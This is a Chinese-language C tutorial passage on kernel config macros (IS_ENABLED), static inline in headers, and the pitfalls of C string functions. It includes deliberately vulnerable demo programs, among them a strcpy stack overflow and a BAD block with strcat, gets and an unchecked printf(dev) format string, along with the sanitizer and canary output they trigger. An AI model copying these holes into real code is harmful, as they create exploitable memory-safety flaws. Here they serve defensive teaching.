從命令列定義巨集用 `gcc -D名字` 或 `gcc -D名字=值`（`-D名字` 等於 `-D名字=1`），取消定義用 `-U名字`。kernel 的設定（`make menuconfig` 選的每一項）存在 `.config`，建置時變成 `include/generated/autoconf.h` 裡的一行行 `#define`：

- 選成 `y`（編進 kernel）→ `#define CONFIG_X 1`；
- 選成 `m`（編成模組）→ `#define CONFIG_X_MODULE 1`；
- 選成 `n`（不要）→ **什麼都不寫**。

### 實驗：同一個開關，兩種寫法

`kconfig.h`（檔案：[`kconfig.h`](../small-project/s1-12-preproc-safety/examples/config/kconfig.h)）從 kernel 7.0 的 [`include/linux/kconfig.h`](https://github.com/torvalds/linux/blob/v7.0/include/linux/kconfig.h) 摘出 `IS_ENABLED` 需要的幾行（GPL-2.0，照貼）：

```c
/* 從 Linux 7.0 include/linux/kconfig.h 摘出 IS_ENABLED 用到的部分（GPL-2.0） */
#define __ARG_PLACEHOLDER_1 0,
#define __take_second_arg(__ignored, val, ...) val

#define __or(x, y)			___or(x, y)
#define ___or(x, y)			____or(__ARG_PLACEHOLDER_##x, y)
#define ____or(arg1_or_junk, y)		__take_second_arg(arg1_or_junk 1, y)

#define __is_defined(x)			___is_defined(x)
#define ___is_defined(val)		____is_defined(__ARG_PLACEHOLDER_##val)
#define ____is_defined(arg1_or_junk)	__take_second_arg(arg1_or_junk 1, 0)

#define IS_BUILTIN(option) __is_defined(option)
#define IS_MODULE(option) __is_defined(option##_MODULE)
#define IS_ENABLED(option) __or(IS_BUILTIN(option), IS_MODULE(option))
```

`feature.c`（檔案：[`feature.c`](../small-project/s1-12-preproc-safety/examples/config/feature.c)）完整原始碼：

```c
#include <stdio.h>
#include "kconfig.h"

static void dump_stats(int n)
{
	printf("stats: %d packets\n", n);
}

int main(void)
{
	int n = 42;

#ifdef CONFIG_STATS
	dump_stats(n);
#endif

	if (IS_ENABLED(CONFIG_STATS))
		dump_stats(n);

	printf("IS_ENABLED = %d\n", IS_ENABLED(CONFIG_STATS));
	return 0;
}
```

**三種設定各編一次**

```sh
gcc -Wall -Wextra feature.c -o off && ./off                                  # 相當於選 n
gcc -Wall -Wextra -DCONFIG_STATS=1 feature.c -o on && ./on                   # 相當於選 y
gcc -Wall -Wextra -DCONFIG_STATS_MODULE=1 feature.c -o mod && ./mod          # 相當於選 m
```

```text
IS_ENABLED = 0
stats: 42 packets
stats: 42 packets
IS_ENABLED = 1
stats: 42 packets
IS_ENABLED = 1
```

- 第 1 行是 `off`：兩種寫法都沒印。
- 第 2～4 行是 `on`：兩種寫法各印一次。
- 第 5～6 行是 `mod`：`#ifdef CONFIG_STATS` 沒印（定義的是 `CONFIG_STATS_MODULE`，不是 `CONFIG_STATS`），`IS_ENABLED` 印了：`y` 和 `m` 它都算「有開」。

**前處理之後，兩種寫法的差別**

```sh
gcc -E -P feature.c | tail -8                    # 沒定義
gcc -E -P -DCONFIG_STATS=1 feature.c | tail -9   # 定義成 1
```

```text
int main(void)
{
 int n = 42;
 if (0)
  dump_stats(n);
 printf("IS_ENABLED = %d\n", 0);
 return 0;
}
int main(void)
{
 int n = 42;
 dump_stats(n);
 if (1)
  dump_stats(n);
 printf("IS_ENABLED = %d\n", 1);
 return 0;
}
```

- 沒定義時，`#ifdef` 那段**整段消失**；`IS_ENABLED` 那段還在，只是變成 `if (0)`。
- `IS_ENABLED(CONFIG_STATS)` 變成一個整數常數 `0` 或 `1`。它怎麼做到的，見下面〈`IS_ENABLED` 怎麼把「有沒有定義」變成 0 或 1〉。

### 為什麼 kernel 偏好 `if (IS_ENABLED(...))`

`if (0)` 裡的程式碼**還是會被編譯器檢查**，只是最佳化時刪掉。`typo.c`（檔案：[`typo.c`](../small-project/s1-12-preproc-safety/examples/config/typo.c)）在兩種寫法裡都把 `dump_stats` 打錯成 `dump_stat`：

```c
#include <stdio.h>
#include "kconfig.h"

static void dump_stats(int n)
{
	printf("stats: %d packets\n", n);
}

int main(void)
{
	int n = 42;

#ifdef CONFIG_STATS
	dump_stat(n);
#endif
	if (IS_ENABLED(CONFIG_STATS))
		dump_stat(n);
	return 0;
}
```

**沒定義 `CONFIG_STATS` 時編譯：只有 `IS_ENABLED` 那邊被抓到**

```sh
gcc -Wall -Wextra -c typo.c -o /dev/null; echo "exit=$?"
```

```text
typo.c: In function ‘main’:
typo.c:17:17: warning: implicit declaration of function ‘dump_stat’; did you mean ‘dump_stats’? [-Wimplicit-function-declaration]
   17 |                 dump_stat(n);
      |                 ^~~~~~~~~
      |                 dump_stats
typo.c: At top level:
typo.c:4:13: warning: ‘dump_stats’ defined but not used [-Wunused-function]
    4 | static void dump_stats(int n)
      |             ^~~~~~~~~~
exit=0
```

- 第 17 行（`IS_ENABLED` 那邊）的錯字被抓到；第 14 行（`#ifdef` 那邊）的同一個錯字**沒有任何訊息**：那段已經被刪掉了。等哪天有人選了 `CONFIG_STATS=y`，才會發現編不過。kernel 有上萬個設定選項，不可能每種組合都編一次，所以 [coding-style 第 21 節](https://docs.kernel.org/process/coding-style.html#conditional-compilation)建議：能用 `if (IS_ENABLED(CONFIG_X))` 就不要用 `#ifdef`，讓每個設定下都檢查到全部的程式碼。
- gcc 13 對沒宣告的函式只給警告（exit=0）；gcc 14 起預設是錯誤，kernel 也一直用 `-Werror=implicit-function-declaration`。
- 第 4 行的 `defined but not used`：兩處都打錯字，`dump_stats` 真的沒人用了。

**死掉的分支，最佳化之後不佔空間**

```sh
for o in -O0 -O2; do gcc $o -c feature.c -o f.o; echo "$o: $(nm f.o | grep dump)"; done
```

```text
-O0: 0000000000000000 t dump_stats
-O2:
```

- `-O0` 時 `if (0)` 裡的呼叫還編出指令，`dump_stats` 還在；`-O2` 時編譯器知道 `if (0)` 永遠不成立，連呼叫帶函式一起刪掉（`dump_stats` 是 `static`，只有這個檔案會用，沒人呼叫就不用留）。kernel 一律用 `-O2` 編，所以兩種寫法產生的機器碼一樣。
- `#ifdef` 還是有用的地方：被包住的程式碼在某個設定下**根本編不過**的時候，例如用到只在 `CONFIG_X` 打開時才存在的 `struct` 欄位或函式宣告。

### `IS_ENABLED` 怎麼把「有沒有定義」變成 0 或 1

前處理器的 `#ifdef` 不能寫在運算式裡，那 `IS_ENABLED` 這個**巨集**怎麼知道 `CONFIG_STATS` 有沒有定義？靠 `##` 和「多一個逗號」。看 `IS_BUILTIN(CONFIG_STATS)`，也就是 `__is_defined(CONFIG_STATS)`，在兩種情況下一步一步展開：

```text
定義了 CONFIG_STATS=1                       沒定義
─────────────────────────────────           ─────────────────────────────────
__is_defined(CONFIG_STATS)                  __is_defined(CONFIG_STATS)
→ ___is_defined(1)                          → ___is_defined(CONFIG_STATS)
   （多一層，讓 CONFIG_STATS 先展開成 1）       （沒定義，展開不了，原文不變）
→ ____is_defined(__ARG_PLACEHOLDER_1)       → ____is_defined(__ARG_PLACEHOLDER_CONFIG_STATS)
   （## 把兩段黏起來）                          （## 黏出一個沒人定義的名字）
→ __take_second_arg(__ARG_PLACEHOLDER_1 1, 0)
                                            → __take_second_arg(__ARG_PLACEHOLDER_CONFIG_STATS 1, 0)
   （代進 ____is_defined 的替換文字）           （代進 ____is_defined 的替換文字）
→ __take_second_arg(0, 1, 0)                （__ARG_PLACEHOLDER_CONFIG_STATS 沒人定義，原文不變）
   （__ARG_PLACEHOLDER_1 定義成「0,」，
     展開後多出一個逗號：0, 1, 0 三個引數）      （一團垃圾 1, 0：兩個引數）
→ 1（第二個引數）                            → 0（第二個引數）
```

上面每一步是照前處理器的規則手動展開的。用 `gcc -E` 把每一步單獨拿出來驗證：`isen.c`（檔案：[`isen.c`](../small-project/s1-12-preproc-safety/examples/config/isen.c)）完整原始碼，每一行是上圖的一步（`kconfig.h` 就是上面那份）：

```c
#include "kconfig.h"
s1: __is_defined(CONFIG_STATS)
s2: ____is_defined(__ARG_PLACEHOLDER_1)
s3: ____is_defined(__ARG_PLACEHOLDER_CONFIG_STATS)
s4: __take_second_arg(0, 1, 0)
s5: __take_second_arg(__ARG_PLACEHOLDER_CONFIG_STATS 1, 0)
s6: ___is_defined(CONFIG_STATS)
s7: IS_MODULE(CONFIG_STATS) IS_ENABLED(CONFIG_STATS) IS_BUILTIN(CONFIG_STATS)
```

**定義了 `CONFIG_STATS=1`**

```sh
gcc -E -P -DCONFIG_STATS=1 isen.c
```

```text
s1: 1
s2: 1
s3: 0
s4: 1
s5: 0
s6: 0
s7: 0 1 1
```

- `s1`：整條展開的結果是 1。`s2`、`s4` 是左欄（定義了）的兩個中間步驟，都得到 1；`s3`、`s5` 是右欄（沒定義）的兩個中間步驟，都得到 0。
- `s6`：**直接**呼叫 `___is_defined(CONFIG_STATS)`，即使定義了也得到 0。因為 `___is_defined` 的參數接在 `##` 旁邊，不會先展開，黏出來的是 `__ARG_PLACEHOLDER_CONFIG_STATS`。這就是為什麼外面要多包一層 `__is_defined`。
- `s7`：`IS_MODULE` 0、`IS_ENABLED` 1、`IS_BUILTIN` 1。

**沒定義**

```sh
gcc -E -P isen.c | grep "s1\|s7"
```

```text
s1: 0
s7: 0 0 0
```

**選成模組（`CONFIG_STATS_MODULE=1`）**

```sh
gcc -E -P -DCONFIG_STATS_MODULE=1 isen.c | grep "s1\|s7"
```

```text
s1: 0
s7: 1 1 0
```

- `IS_BUILTIN` 是 0、`IS_MODULE` 是 1，`IS_ENABLED`（兩個的 `__or`）是 1。

- 關鍵在 `__ARG_PLACEHOLDER_1` 被定義成 `0,`，**帶一個逗號**。定義成 1 的設定會黏出這個名字，展開後多出一個逗號，把後面的 `1` 推到「第二個引數」的位置；沒定義的設定黏出的名字什麼都不是，`1` 還是第一個引數的一部分，第二個引數是後面的 `0`。
- 中間多一層 `___is_defined`，是第三節 `XSTR` 的同一招：參數接在 `##` 旁邊不會先展開，所以先經過一層，讓 `CONFIG_STATS` 換成 `1`。
- `IS_MODULE` 一樣，只是先用 `option##_MODULE` 黏出 `CONFIG_STATS_MODULE`；`IS_ENABLED` 是兩個的 `__or`。

---

## 六、標頭檔裡的函式：為什麼一定是 `static inline`

第四節的結論是「能寫成函式就寫成函式」。可是像 `max`、`list_add` 這種很短、到處都要用的函式，每次呼叫都要 `call`／`ret` 太浪費，最好**展開**在呼叫的地方——這就要讓每個 `.c` 都看得到函式的**定義**，也就是把定義寫在標頭檔裡。問題是：標頭檔會被好幾個 `.c` 貼進去，函式定義寫在標頭檔裡會發生什麼事？

### 實驗：同一個函式，三種寫法放進標頭檔

三個資料夾（檔案：[`inline/`](../small-project/s1-12-preproc-safety/examples/inline/)）的 `main.c`、`a.c` 一模一樣，兩個都 `#include "util.h"`、都呼叫 `clamp`：

```c
/* main.c */
#include <stdio.h>
#include "util.h"

int a_value(void);

int main(void)
{
	printf("%d %d\n", clamp(-5, 0, 100), a_value());
	return 0;
}
```

```c
/* a.c */
#include "util.h"

int a_value(void)
{
	return clamp(150, 0, 100);
}
```

`util.h` 只差在 `clamp` 前面那幾個字。`sinl/util.h`（檔案：[`sinl/util.h`](../small-project/s1-12-preproc-safety/examples/inline/sinl/util.h)）是：

```c
#ifndef UTIL_H
#define UTIL_H

static inline int clamp(int x, int lo, int hi)
{
	if (x < lo)
		return lo;
	if (x > hi)
		return hi;
	return x;
}

#endif
```

[`plain/util.h`](../small-project/s1-12-preproc-safety/examples/inline/plain/util.h) 是 `int clamp(…)`（什麼都不加），[`inl/util.h`](../small-project/s1-12-preproc-safety/examples/inline/inl/util.h) 是 `inline int clamp(…)`（只加 `inline`）。

**① 什麼都不加：連結時重複定義**

```sh
cd plain && gcc -Wall -Wextra -O0 main.c a.c -o app   # -O2 結果一樣
```

```text
/usr/bin/ld: /tmp/cchYi7uH.o: in function `clamp':
a.c:(.text+0x0): multiple definition of `clamp'; /tmp/ccTjMyIx.o:main.c:(.text+0x0): first defined here
collect2: error: ld returned 1 exit status
```

- `main.c` 和 `a.c` 都貼進了 `clamp` 的定義，兩個 `.o` 都有一個全域的 `clamp`，連結時撞名。這是[第 6 課〈三種錯誤，各發生在哪一步〉](./多檔案的C程式-標頭檔、static與extern、連結錯誤與make.md#三種錯誤各發生在哪一步)的「重複定義」。include guard 救不了：它只防**同一個 `.c`** 貼兩次，管不到兩個不同的 `.c`。

**② 只加 `inline`：`-O0` 時找不到**

```sh
cd inl && gcc -Wall -Wextra -O0 main.c a.c -o app
```

```text
/usr/bin/ld: /tmp/cc5tHXb1.o: in function `main':
main.c:(.text+0x24): undefined reference to `clamp'
/usr/bin/ld: /tmp/cchBDxdA.o: in function `a_value':
a.c:(.text+0x18): undefined reference to `clamp'
collect2: error: ld returned 1 exit status
```

```sh
cd inl && gcc -Wall -Wextra -O2 main.c a.c -o app && ./app
```

```text
0 100
```

- 剛好反過來：不是太多，是**一份都沒有**。C99 的規則：只寫 `inline`（沒有 `static`、也沒有 `extern`）的定義，叫「inline 定義」，它**只給編譯器拿來展開用，不產生一份可以被連結的函式**。
- `-O2` 時編譯器把兩個呼叫都展開了，不需要那份函式，所以能跑；`-O0` 不展開，照樣 `call clamp`，連結時兩邊都找不到。**同一份程式碼，能不能編過取決於最佳化等級**，這是最糟的那種錯誤。
- 標準的補法是在某一個 `.c` 裡寫一行 `extern inline int clamp(int x, int lo, int hi);`，讓那個 `.c` 產生唯一的一份。可是這要記得、而且規則跟 C++、跟舊的 GNU89 都不一樣，容易錯。

**③ `static inline`：怎麼編都對**

```sh
cd sinl && gcc -Wall -Wextra -O0 main.c a.c -o app && ./app   # -O2 結果一樣
```

```text
0 100
```

```sh
cd sinl && for o in -O0 -O2; do gcc $o -c main.c -o main.o; gcc $o -c a.c -o a.o; echo "$o main.o: $(nm main.o | grep clamp) | a.o: $(nm a.o | grep clamp)"; done
```

```text
-O0 main.o: 0000000000000000 t clamp | a.o: 0000000000000000 t clamp
-O2 main.o:  | a.o: 
```

- `static`（[第 6 課〈檔案層級的 `static`〉](./多檔案的C程式-標頭檔、static與extern、連結錯誤與make.md#檔案層級的-static讓名字變成-local)）讓每個 `.c` 的 `clamp` 都是自己的 `LOCAL` 符號（小寫 `t`），彼此不撞名；`-O0` 時每個 `.o` 各有一份，`-O2` 時都展開了，一份都不留。
- `inline` 在這裡的作用是**不讓沒用到的檔案收到警告**：只寫 `static`，有個 `.c` 貼了標頭檔卻沒呼叫 `clamp` 時，gcc 會說 `‘clamp’ defined but not used [-Wunused-function]`（本機實測：寫一個只 `#include` 不呼叫的 `.c` 編譯，`static` 版警告、`static inline` 版沒有）。`inline` 是對編譯器的**建議**，要不要真的展開，它自己決定（`-O0` 就不展開）；kernel 要強制展開時用 `__always_inline`。
- kernel 的規定（[coding-style 第 15 節〈The inline disease〉](https://docs.kernel.org/process/coding-style.html#the-inline-disease)）：不要到處加 `inline`，原文 *"A reasonable rule of thumb is to not put inline at functions that have more than 3 lines of code in them."* `.c` 檔裡的 `static` 函式不必寫 `inline`，編譯器自己會判斷；`inline` 主要用在標頭檔裡的小函式。

| 標頭檔裡寫 | 兩個 `.c` 都貼進來 | 原因 |
|---|---|---|
| `int f(…) { … }` | 連結錯誤：`multiple definition` | 兩份全域定義 |
| `inline int f(…) { … }` | `-O0` 連結錯誤：`undefined reference`；`-O2` 可能成功 | inline 定義不產生可連結的函式 |
| `static int f(…) { … }` | 成功，沒用到的 `.c` 會警告 `defined but not used` | 各一份 `LOCAL` |
| `static inline int f(…) { … }` | 成功，不警告 | 各一份 `LOCAL`，沒用到就不產生 |

---

## 七、字串函式的陷阱

C 的字串是「`'\0'` 結尾的 `char` 陣列」（[第 3 課第四節](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#四字串以-0-結尾的-char-陣列)），函式只拿到一個 `char *`，**不知道目的地陣列有多大**（[第 3 課第三節：陣列傳進函式就退化成指標](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#三陣列名稱什麼時候變成指標什麼時候不會)）。每一個「複製字串」的函式都要回答兩個問題：**放不下時怎麼辦？**、**一定會補 `'\0'` 嗎？**

### 總表

| 函式 | 原型 | 放不下時 | 一定補 `'\0'`？ | 回傳 | kernel 裡 |
|---|---|---|---|---|---|
| `strcpy` | `char *strcpy(char *dst, const char *src);` | **寫爆**（它不知道 `dst` 多大） | 是 | `dst` | 禁用 |
| `strcat` | `char *strcat(char *dst, const char *src);` | **寫爆**（只看 `dst` 現在的結尾，不知道 `dst` 多大） | 是 | `dst` | 不該用（改用 `scnprintf` 一段一段接） |
| `strncat` | `char *strncat(char *dst, const char *src, size_t n);` | `n` 是「最多**接**幾個字元」，**不是** `dst` 的大小；傳 `sizeof(dst)` 照樣寫爆 | 是（接完一定補，所以 `dst` 要再多 1 byte） | `dst`（看不出有沒有截斷） | 少用 |
| `gets` | `char *gets(char *s);` | **一定可能寫爆**：讀一整行，不知道 `s` 多大，沒有任何辦法限制 | 是 | `s`；讀到結尾回傳 `NULL` | C11 已從標準刪除，glibc 的標頭檔在 C11 以後不宣告它；用 `fgets` |
| `strncpy` | `char *strncpy(char *dst, const char *src, size_t n);` | 寫滿 `n` 個就停 | **否**：`src` 長度 ≥ `n` 時不補；比 `n` 短時把剩下的**全部補 0** | `dst`（看不出有沒有截斷） | 已移除 |
| `strlcpy` | `size_t strlcpy(char *dst, const char *src, size_t size);` | 截斷成 `size - 1` 個 | 是（`size` > 0 時） | `strlen(src)`：≥ `size` 就是截斷了 | 禁用 |
| `strscpy`（只有 kernel） | `ssize_t strscpy(char *dst, const char *src, size_t size);` | 截斷成 `size - 1` 個 | 是（`size` > 0 時） | 複製了幾個；截斷或 `size` 是 0 時回傳 `-E2BIG` | **該用這個** |
| `snprintf` | `int snprintf(char *dst, size_t size, const char *fmt, ...);` | 截斷成 `size - 1` 個 | 是（`size` > 0 時） | **本來要寫幾個**（不含 `'\0'`）：≥ `size` 就是截斷了 | 有；另有 `scnprintf`（回傳實際寫進去幾個） |
| `sprintf` | `int sprintf(char *dst, const char *fmt, ...);` | **寫爆**（沒有大小參數） | 是 | 寫了幾個（不含 `'\0'`） | 不該用（用 `snprintf`／`scnprintf`） |
| `memcpy` | `void *memcpy(void *dst, const void *src, size_t n);` | 照抄 `n` 個（大小由呼叫者負責） | 不管字串 | `dst` | 常用 |
| `memmove` | `void *memmove(void *dst, const void *src, size_t n);` | 同上，但**兩塊重疊也正確** | 不管字串 | `dst` | 常用 |

`strlcpy` 是 BSD 來的，glibc 2.38 起才有（本機 2.39，`<string.h>` 有它）。kernel 的 `strscpy` 跟 `strlcpy` 差在回傳值：`strlcpy` 要先把 `src` **整個**走完（`strlen`）才能回傳，`src` 不是可信的字串（沒有 `'\0'`、或在別的行程正在改的記憶體）時會越界讀；`strscpy` 最多只讀 `size` 個（[deprecated.rst〈strlcpy()〉](https://docs.kernel.org/process/deprecated.html#strlcpy)）。

### 實驗：`strcpy` 寫爆 8 byte 的陣列

`over.c`（檔案：[`over.c`](../small-project/s1-12-preproc-safety/examples/string/over.c)）完整原始碼：

```c
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv)
{
	char name[8];

	if (argc < 2)
		return 1;
	strcpy(name, argv[1]);
	printf("name = %s\n", name);
	return 0;
}
```

**`-O0`：放得下的正常，放不下的被 canary 抓到**

```sh
gcc -Wall -Wextra -O0 over.c -o over0
./over0 abc; echo "exit=$?"
./over0 kernel-developer; echo "exit=$?"
```

```text
name = abc
exit=0
*** stack smashing detected ***: terminated
exit=134
```

- `kernel-developer` 是 16 個字，加 `'\0'` 要 17 byte，寫進 8 byte 的 `name`，多出來的 9 byte 蓋到後面的東西。`main` 要回傳時，glibc 發現「堆疊上的檢查值被改了」，印出 `*** stack smashing detected ***` 並呼叫 `abort()`，結束狀態 134（128＋`SIGABRT` 的 6）。這個檢查值叫 **canary**，[第 3 課〈下場二〉](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#下場二被堆疊保護抓到)看過，第八節看它在組合語言裡長怎樣。
- gcc 編譯時沒有任何警告：`argv[1]` 多長，編譯時不知道。

**`-O2`：在寫爆**之前**就被抓到**

```sh
gcc -Wall -Wextra -O2 over.c -o over2 && ./over2 kernel-developer; echo "exit=$?"
```

```text
*** buffer overflow detected ***: terminated
exit=134
```

- 訊息不一樣了。Ubuntu 的 gcc 在 `-O1` 以上自動定義 `_FORTIFY_SOURCE=3`（本機 `gcc -O2 -dM -E -x c /dev/null | grep FORTIFY` → `#define _FORTIFY_SOURCE 3`），glibc 的標頭檔就把 `strcpy(name, …)` 換成 `__strcpy_chk(name, …, 8)`：編譯器知道 `name` 是 8 byte，把大小一起傳進去，複製之前先檢查，放不下就直接結束。**這是寫之前就擋下，canary 是寫完、函式要回傳時才發現。**
- `-O0` 沒有 FORTIFY，因為要靠最佳化器去算 `name` 有多大。

**ASan：指出是哪一行、寫了幾 byte**

```sh
gcc -g -fsanitize=address over.c -o overa && ./overa kernel-developer 2>&1 | head -4
```

```text
=================================================================
==57007==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x707221300028 at pc 0x7072238a7923 bp 0x7fffd5b62400 sp 0x7fffd5b61ba8
WRITE of size 17 at 0x707221300028 thread T0
    #0 0x7072238a7922 in strcpy ../../../../src/libsanitizer/asan/asan_interceptors.cpp:563
```

- `WRITE of size 17`：`strcpy` 要寫 17 byte；報告後面幾行（這裡截掉）指到 `over.c:10`。ASan 的用法見[第 3 課第七節](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#七addresssanitizer在第一次越界的當下抓到它)。

**剛好多 1 byte 時，canary 沒抓到**

```sh
for s in abcdefg abcdefgh abcdefghi; do printf "%-10s len=%d: " $s ${#s}; ./over0 $s 2>&1; done
```

```text
abcdefg    len=7: name = abcdefg
abcdefgh   len=8: name = abcdefgh
abcdefghi  len=9: *** stack smashing detected ***: terminated
```

- 8 個字加 `'\0'` 是 9 byte，已經越界 1 byte，canary 卻沒有反應。原因在第八節〈canary 的最低 byte 一定是 0〉：多寫的那 1 byte 正好是 `'\0'`，寫在 canary 最低的那個 byte 上，而那個 byte 本來就是 0，**值沒有變**，檢查不出來。越界照樣發生了，只是這次剛好沒造成傷害。

### 實驗：`strncpy` 的兩個怪行為

`ncpy.c`（檔案：[`ncpy.c`](../small-project/s1-12-preproc-safety/examples/string/ncpy.c)）完整原始碼。先把兩個陣列填滿 `'X'`，看 `strncpy` 改了哪些 byte：

```c
#include <stdio.h>
#include <string.h>

static void dump(const char *label, const char *p, size_t n)
{
	printf("%-8s", label);
	for (size_t i = 0; i < n; i++)
		printf(" %02x", (unsigned char)p[i]);
	printf("\n");
}

int main(void)
{
	char a[8], b[8];

	memset(a, 'X', sizeof(a));
	memset(b, 'X', sizeof(b));

	strncpy(a, "hi", sizeof(a));
	strncpy(b, "kernel-dev", sizeof(b));

	dump("a:", a, sizeof(a));
	dump("b:", b, sizeof(b));
	printf("strnlen(b, 8) = %zu\n", strnlen(b, sizeof(b)));
	return 0;
}
```

```sh
gcc -Wall -Wextra ncpy.c -o ncpy && ./ncpy
```

```text
ncpy.c: In function ‘main’:
ncpy.c:20:9: warning: ‘strncpy’ output truncated copying 8 bytes from a string of length 10 [-Wstringop-truncation]
   20 |         strncpy(b, "kernel-dev", sizeof(b));
      |         ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
a:       68 69 00 00 00 00 00 00
b:       6b 65 72 6e 65 6c 2d 64
strnlen(b, 8) = 8
```

- `a`：`hi`（`68 69`）後面的 6 個 `'X'`（`58`）**全部變成 0**。`strncpy` 在 `src` 比 `n` 短時，把剩下的位置全部補 0：要複製 2 個字，卻寫了 8 byte。目的地是 4096 byte 的緩衝區時，每次都要寫 4096 byte。
- `b`：`kernel-d`，8 個 byte 全部是字，**沒有 `'\0'`**。`strnlen(b, 8)` 是 8，表示前 8 個 byte 裡找不到 `'\0'`。之後 `printf("%s", b)` 會一直往後讀，直到碰巧遇到一個 0。
- 編譯時 gcc 看得出常數字串太長，給了 `-Wstringop-truncation`；長度是執行時才知道的就沒有警告。
- `strncpy` 本來是設計給「固定寬度、不一定以 `'\0'` 結尾的欄位」用的（例如舊 Unix 目錄項目裡 14 byte 的檔名），從來就不是「安全版的 `strcpy`」。kernel 已經把它完全移除了（[deprecated.rst〈strncpy() on NUL-terminated strings〉](https://docs.kernel.org/process/deprecated.html#strncpy)，本機 7.0 的標頭檔還有宣告）。

### 實驗：`snprintf` 與 `strlcpy` 的回傳值能抓到截斷

`trunc.c`（檔案：[`trunc.c`](../small-project/s1-12-preproc-safety/examples/string/trunc.c)）完整原始碼：

```c
#include <stdio.h>
#include <string.h>

int main(void)
{
	char d[8];
	int n;
	size_t m;

	n = snprintf(d, sizeof(d), "%s-%d", "eth", 12);
	printf("snprintf: %d \"%s\"\n", n, d);
	n = snprintf(d, sizeof(d), "%s-%d", "wlan", 12345);
	printf("snprintf: %d \"%s\"\n", n, d);

	m = strlcpy(d, "lo", sizeof(d));
	printf("strlcpy:  %zu \"%s\"\n", m, d);
	m = strlcpy(d, "kernel-dev", sizeof(d));
	printf("strlcpy:  %zu \"%s\"\n", m, d);
	return 0;
}
```

```sh
gcc -Wall -Wextra trunc.c -o trunc && ./trunc
```

```text
trunc.c: In function ‘main’:
trunc.c:12:40: warning: ‘%d’ directive output truncated writing 5 bytes into a region of size 3 [-Wformat-truncation=]
   12 |         n = snprintf(d, sizeof(d), "%s-%d", "wlan", 12345);
      |                                        ^~
trunc.c:12:13: note: ‘snprintf’ output 11 bytes into a destination of size 8
   12 |         n = snprintf(d, sizeof(d), "%s-%d", "wlan", 12345);
      |             ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
snprintf: 6 "eth-12"
snprintf: 10 "wlan-12"
strlcpy:  2 "lo"
strlcpy:  10 "kernel-"
```

- `"eth-12"` 6 個字放得下，回傳 6。
- `"wlan-12345"` 要 10 個字，`d` 只有 8 byte，所以只放了 7 個字 `wlan-12` 加 `'\0'`；回傳值是 **10**，不是 7。所以檢查截斷的寫法是：

  ```c
  if (n < 0 || (size_t)n >= sizeof(d))
  	/* 出錯或截斷了 */;
  ```

- `strlcpy` 一樣：回傳 `strlen(src)`。`"kernel-dev"` 是 10，≥ 8 就是截斷了，`d` 裡是 7 個字 `kernel-` 加 `'\0'`。
- 兩個都**一定補 `'\0'`**，這是它們跟 `strncpy` 最大的差別。

### 實驗：`memcpy` 的兩塊不能重疊

`overlap.c`（檔案：[`overlap.c`](../small-project/s1-12-preproc-safety/examples/string/overlap.c)）完整原始碼，把字串往後挪 2 格：

```c
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv)
{
	char s[16] = "abcdefgh";

	(void)argv;
	if (argc > 1)
		memcpy(s + 2, s, 6);
	else
		memmove(s + 2, s, 6);
	printf("%s\n", s);
	return 0;
}
```

```sh
gcc -g -fsanitize=address overlap.c -o overlapa && ./overlapa && ./overlapa x 2>&1 | head -2
```

```text
ababcdef
=================================================================
==57113==ERROR: AddressSanitizer: memcpy-param-overlap: memory ranges [0x713f69b00022,0x713f69b00028) and [0x713f69b00020, 0x713f69b00026) overlap
```

- `memmove` 版印 `ababcdef`：前兩個 `ab` 不動，`abcdef` 被搬到第 2～7 格。
- `memcpy` 版被 ASan 擋下：`[s+2, s+8)` 和 `[s, s+6)` 重疊。C 標準說重疊時 `memcpy` 是**未定義行為**：它可以從前往後抄、從後往前抄、一次抄 16 byte，結果看實作，所以不要依賴它「剛好對了」（本機不開 ASan 時也印 `ababcdef`，但換一個 glibc 版本、換一個長度就不一定）。兩塊可能重疊就用 `memmove`。

### 實驗：`strncat` 的 `n` 不是目的地大小，以及另外四個不能用的寫法

總表裡 `strcat`、`strncat`、`sprintf`、`gets` 的問題跟 `strcpy` 一樣：函式不知道目的地有多大。這一節只示範**正確**的 `strncat` 怎麼算 `n`；會寫爆的四種寫法**只編譯、看 gcc 的警告，不執行**。

`cat.c`（檔案：[`cat.c`](../small-project/s1-12-preproc-safety/examples/string/cat.c)）完整原始碼。`path` 只有 12 byte，`argv[1]` 可以換成不同長度的裝置名稱：

```c
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv)
{
	char path[12] = "/dev/";
	char line[16];
	const char *dev = argc > 1 ? argv[1] : "tty0";

	strncat(path, dev, sizeof(path) - strlen(path) - 1);
	printf("path = \"%s\" (strlen %zu)\n", path, strlen(path));

	snprintf(line, sizeof(line), "%s", path);
#ifdef BAD
	strcat(path, "ttyUSB0-long");
	strncat(path, dev, sizeof(path));
	sprintf(line, "device=%s", "ttyUSB0-long");
	printf(dev);
	gets(line);
#endif
	printf("line = \"%s\"\n", line);
	return 0;
}
```

**正確的 `strncat`：`n` ＝ 剩下的空間 − 1**

```sh
gcc -Wall -Wextra cat.c -o cat && ./cat && ./cat ttyUSB0-long
```

```text
path = "/dev/tty0" (strlen 9)
line = "/dev/tty0"
path = "/dev/ttyUSB" (strlen 11)
line = "/dev/ttyUSB"
```

- `strncat(dst, src, n)` 的 `n` 是「最多從 `src` 接幾個字元」，接完**再補一個 `'\0'`**。所以 `n` 要算成「`dst` 的大小 − 已經用掉的 − 1」：`sizeof(path) - strlen(path) - 1` ＝ 12 − 5 − 1 ＝ 6。
- 第二次執行：`ttyUSB0-long` 只接了前 6 個字元 `ttyUSB`，`strlen` 是 11，加上 `'\0'` 剛好 12 byte。結果被截斷了，`strncat` 不會告訴你（回傳值只是 `dst`）。

**四種會寫爆的寫法：只編譯，看 gcc 抓到什麼**

```sh
gcc -Wall -Wextra -DBAD -c cat.c -o /dev/null 2>&1 | grep -E "warning|error"   # -c：只編譯不連結，不產生執行檔
```

```text
cat.c:18:9: warning: format not a string literal and no format arguments [-Wformat-security]
cat.c:19:9: warning: implicit declaration of function ‘gets’; did you mean ‘fgets’? [-Wimplicit-function-declaration]
